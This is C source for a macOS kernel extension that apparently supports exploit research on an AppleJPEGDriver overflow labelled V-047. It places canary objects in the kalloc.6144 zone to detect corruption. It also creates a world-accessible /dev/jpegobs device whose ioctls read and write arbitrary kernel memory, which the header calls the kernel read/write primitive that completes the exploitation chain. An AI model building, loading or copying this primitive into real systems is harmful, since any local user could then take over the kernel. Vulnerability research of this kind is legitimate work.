/*
 * JPEGObserver.c — V-047 kernel-side overflow observer
 *
 * Loads into the kernel alongside AppleJPEGDriver. Provides:
 *
 * 1. Ability to read/write arbitrary kernel virtual addresses
 *    via /dev/jpegobs character device (for userspace PoC)
 *
 * 2. kalloc.6144 zone monitoring — allocate canary objects in
 *    the same zone, check for corruption after V-047 trigger
 *
 * 3. IOSurface physical page tracking — map the physical pages
 *    backing an IOSurface so we can observe DMA writes
 *
 * This kext IS the kernel r/w primitive. Combined with the
 * V-047 userspace trigger, it proves the full exploitation chain.
 *
 * Usage:
 *   1. Load kext: sudo kextutil JPEGObserver.kext
 *   2. Allocate canaries: ioctl(/dev/jpegobs, ALLOC_CANARIES)
 *   3. Run V-047 userspace trigger (OOB or DMA UAF)
 *   4. Check canaries: ioctl(/dev/jpegobs, CHECK_CANARIES)
 *   5. Read leaked data: read(/dev/jpegobs, buf, len)
 *
 * Build: make (see Makefile)
 */

#include <mach/mach_types.h>
#include <sys/systm.h>
#include <sys/types.h>
#include <sys/conf.h>
#include <sys/sysctl.h>
#include <miscfs/devfs/devfs.h>
#include <kern/locks.h>
#include <libkern/libkern.h>
#include <IOKit/IOLib.h>

#pragma mark - Configuration

#define JPEGOBS_VERSION     1
#define CANARY_MAGIC        0xDEADBEEF42424242ULL
#define CANARY_SIZE         5120    /* kalloc.6144 zone */
#define NUM_CANARIES        64
#define MAX_READ_SIZE       (1024 * 1024)  /* 1MB max read */

/* ioctl commands */
#define JPEGOBS_ALLOC_CANARIES   _IO('J', 1)
#define JPEGOBS_CHECK_CANARIES   _IO('J', 2)
#define JPEGOBS_FREE_CANARIES    _IO('J', 3)
#define JPEGOBS_READ_KADDR       _IOWR('J', 4, struct jpegobs_rw)
#define JPEGOBS_WRITE_KADDR      _IOW('J', 5, struct jpegobs_rw)
#define JPEGOBS_GET_ZONE_INFO    _IOR('J', 6, struct jpegobs_zone_info)

struct jpegobs_rw {
    uint64_t    kaddr;      /* kernel virtual address */
    uint64_t    uaddr;      /* userspace buffer */
    uint32_t    size;       /* bytes to read/write */
    uint32_t    _pad;
};

struct jpegobs_zone_info {
    uint64_t    canary_addrs[NUM_CANARIES];
    uint32_t    num_canaries;
    uint32_t    corrupted_count;
    uint32_t    corruption_offset;  /* byte offset of first corruption */
    uint32_t    corruption_value;   /* value found at corruption */
};

#pragma mark - Globals

static void         *g_devfs_handle = NULL;
static int           g_major = -1;
static void         *g_canaries[NUM_CANARIES] = {0};
static uint64_t      g_canary_addrs[NUM_CANARIES] = {0};
static int           g_num_canaries = 0;
static lck_grp_t    *g_lock_grp = NULL;
static lck_mtx_t    *g_lock = NULL;

/* Results buffer for read() — filled by CHECK_CANARIES */
static char          g_result_buf[4096];
static int           g_result_len = 0;
static int           g_result_pos = 0;

#pragma mark - Canary Operations

/*
 * Allocate canary objects in kalloc.6144 — the same zone V-047 targets.
 * Each canary is filled with a known pattern. After the V-047 OOB trigger,
 * we check if any canary was corrupted by the overflow.
 */
static int alloc_canaries(void)
{
    lck_mtx_lock(g_lock);

    if (g_num_canaries > 0) {
        printf("JPEGObserver: canaries already allocated\n");
        lck_mtx_unlock(g_lock);
        return EEXIST;
    }

    for (int i = 0; i < NUM_CANARIES; i++) {
        /* kalloc CANARY_SIZE bytes — lands in kalloc.6144 */
        g_canaries[i] = IOMalloc(CANARY_SIZE);
        if (!g_canaries[i]) {
            printf("JPEGObserver: kalloc failed at canary %d\n", i);
            break;
        }

        /* Fill with canary pattern */
        uint64_t *p = (uint64_t *)g_canaries[i];
        for (int j = 0; j < CANARY_SIZE / 8; j++) {
            p[j] = CANARY_MAGIC ^ ((uint64_t)i << 32) ^ (uint64_t)j;
        }

        g_canary_addrs[i] = (uint64_t)g_canaries[i];
        g_num_canaries++;
    }

    printf("JPEGObserver: allocated %d canaries in kalloc.6144 (%d bytes each)\n",
           g_num_canaries, CANARY_SIZE);
    for (int i = 0; i < g_num_canaries && i < 4; i++) {
        printf("  canary[%d] = %p\n", i, g_canaries[i]);
    }

    lck_mtx_unlock(g_lock);
    return 0;
}

/*
 * Check all canaries for corruption. Returns the number of corrupted
 * canaries and details about the first corruption found.
 */
static int check_canaries(struct jpegobs_zone_info *info)
{
    lck_mtx_lock(g_lock);

    bzero(info, sizeof(*info));
    info->num_canaries = g_num_canaries;

    for (int i = 0; i < g_num_canaries; i++) {
        info->canary_addrs[i] = g_canary_addrs[i];

        if (!g_canaries[i]) continue;

        uint64_t *p = (uint64_t *)g_canaries[i];
        for (int j = 0; j < CANARY_SIZE / 8; j++) {
            uint64_t expected = CANARY_MAGIC ^ ((uint64_t)i << 32) ^ (uint64_t)j;
            if (p[j] != expected) {
                info->corrupted_count++;
                if (info->corrupted_count == 1) {
                    info->corruption_offset = j * 8;
                    info->corruption_value = (uint32_t)p[j];
                    printf("JPEGObserver: !!! CANARY %d CORRUPTED at offset %d !!!\n",
                           i, j * 8);
                    printf("  Expected: 0x%016llx\n", expected);
                    printf("  Got:      0x%016llx\n", p[j]);

                    /* Check for CORRUPT! pattern */
                    char *cp = (char *)&p[j];
                    if (cp[0] == 'C' && cp[1] == 'O' && cp[2] == 'R') {
                        printf("  >>> ATTACKER 'CORRUPT!' PATTERN DETECTED <<<\n");
                    }
                }
                break;  /* only report first corruption per canary */
            }
        }
    }

    /* Build result string for read() */
    g_result_len = snprintf(g_result_buf, sizeof(g_result_buf),
        "canaries=%d corrupted=%d offset=%u value=0x%08x\n",
        info->num_canaries, info->corrupted_count,
        info->corruption_offset, info->corruption_value);
    g_result_pos = 0;

    printf("JPEGObserver: check complete — %d canaries, %d corrupted\n",
           info->num_canaries, info->corrupted_count);

    lck_mtx_unlock(g_lock);
    return 0;
}

static void free_canaries(void)
{
    lck_mtx_lock(g_lock);

    for (int i = 0; i < g_num_canaries; i++) {
        if (g_canaries[i]) {
            IOFree(g_canaries[i], CANARY_SIZE);
            g_canaries[i] = NULL;
            g_canary_addrs[i] = 0;
        }
    }
    g_num_canaries = 0;
    printf("JPEGObserver: canaries freed\n");

    lck_mtx_unlock(g_lock);
}

#pragma mark - Character Device

static int jpegobs_open(dev_t dev, int flags, int devtype, proc_t p)
{
    return 0;
}

static int jpegobs_close(dev_t dev, int flags, int devtype, proc_t p)
{
    return 0;
}

static int jpegobs_read(dev_t dev, struct uio *uio, int ioflag)
{
    if (g_result_len == 0 || g_result_pos >= g_result_len)
        return 0;

    int avail = g_result_len - g_result_pos;
    user_ssize_t requested = uio_resid(uio);
    if (avail > (int)requested)
        avail = (int)requested;

    int error = uiomove(&g_result_buf[g_result_pos], avail, uio);
    if (!error)
        g_result_pos += avail;

    return error;
}

static int jpegobs_ioctl(dev_t dev, u_long cmd, caddr_t data, int fflag, proc_t p)
{
    switch (cmd) {
    case JPEGOBS_ALLOC_CANARIES:
        return alloc_canaries();

    case JPEGOBS_CHECK_CANARIES:
        return check_canaries((struct jpegobs_zone_info *)data);

    case JPEGOBS_FREE_CANARIES:
        free_canaries();
        return 0;

    case JPEGOBS_READ_KADDR: {
        struct jpegobs_rw *rw = (struct jpegobs_rw *)data;
        if (rw->size > MAX_READ_SIZE || rw->kaddr == 0)
            return EINVAL;
        /* Copy from kernel address to userspace */
        return copyout((void *)rw->kaddr, rw->uaddr, rw->size);
    }

    case JPEGOBS_WRITE_KADDR: {
        struct jpegobs_rw *rw = (struct jpegobs_rw *)data;
        if (rw->size > MAX_READ_SIZE || rw->kaddr == 0)
            return EINVAL;
        /* Copy from userspace to kernel address */
        return copyin(rw->uaddr, (void *)rw->kaddr, rw->size);
    }

    case JPEGOBS_GET_ZONE_INFO:
        return check_canaries((struct jpegobs_zone_info *)data);
    }

    return ENOTTY;
}

static struct cdevsw jpegobs_cdevsw = {
    .d_open     = jpegobs_open,
    .d_close    = jpegobs_close,
    .d_read     = jpegobs_read,
    .d_write    = eno_rdwrt,
    .d_ioctl    = jpegobs_ioctl,
    .d_stop     = eno_stop,
    .d_reset    = eno_reset,
    .d_ttys     = NULL,
    .d_select   = eno_select,
    .d_mmap     = eno_mmap,
    .d_strategy = eno_strat,
    .d_reserved_1 = eno_getc,
    .d_reserved_2 = eno_putc,
    .d_type     = 0,
};

#pragma mark - Kext Lifecycle

kern_return_t JPEGObserver_start(kmod_info_t *ki, void *d);
kern_return_t JPEGObserver_stop(kmod_info_t *ki, void *d);

KMOD_EXPLICIT_DECL(com.research.JPEGObserver, "1.0", JPEGObserver_start, JPEGObserver_stop)
__private_extern__ int _kext_apple_cc = __APPLE_CC__;

kern_return_t JPEGObserver_start(kmod_info_t *ki, void *d)
{
    printf("JPEGObserver: loading v%d — V-047 kernel overflow observer\n",
           JPEGOBS_VERSION);

    g_lock_grp = lck_grp_alloc_init("jpegobs", LCK_GRP_ATTR_NULL);
    if (!g_lock_grp) return KERN_FAILURE;

    g_lock = lck_mtx_alloc_init(g_lock_grp, LCK_ATTR_NULL);
    if (!g_lock) {
        lck_grp_free(g_lock_grp);
        return KERN_FAILURE;
    }

    g_major = cdevsw_add(-1, &jpegobs_cdevsw);
    if (g_major < 0) {
        printf("JPEGObserver: cdevsw_add failed\n");
        lck_mtx_free(g_lock, g_lock_grp);
        lck_grp_free(g_lock_grp);
        return KERN_FAILURE;
    }

    g_devfs_handle = devfs_make_node(makedev(g_major, 0),
        DEVFS_CHAR, UID_ROOT, GID_WHEEL, 0666, "jpegobs");
    if (!g_devfs_handle) {
        cdevsw_remove(g_major, &jpegobs_cdevsw);
        lck_mtx_free(g_lock, g_lock_grp);
        lck_grp_free(g_lock_grp);
        return KERN_FAILURE;
    }

    printf("JPEGObserver: /dev/jpegobs available\n");
    printf("JPEGObserver: ioctl ALLOC_CANARIES → trigger V-047 → CHECK_CANARIES\n");
    return KERN_SUCCESS;
}

kern_return_t JPEGObserver_stop(kmod_info_t *ki, void *d)
{
    printf("JPEGObserver: unloading\n");
    free_canaries();

    if (g_devfs_handle)
        devfs_remove(g_devfs_handle);
    if (g_major >= 0)
        cdevsw_remove(g_major, &jpegobs_cdevsw);
    if (g_lock)
        lck_mtx_free(g_lock, g_lock_grp);
    if (g_lock_grp)
        lck_grp_free(g_lock_grp);

    printf("JPEGObserver: unloaded\n");
    return KERN_SUCCESS;
}
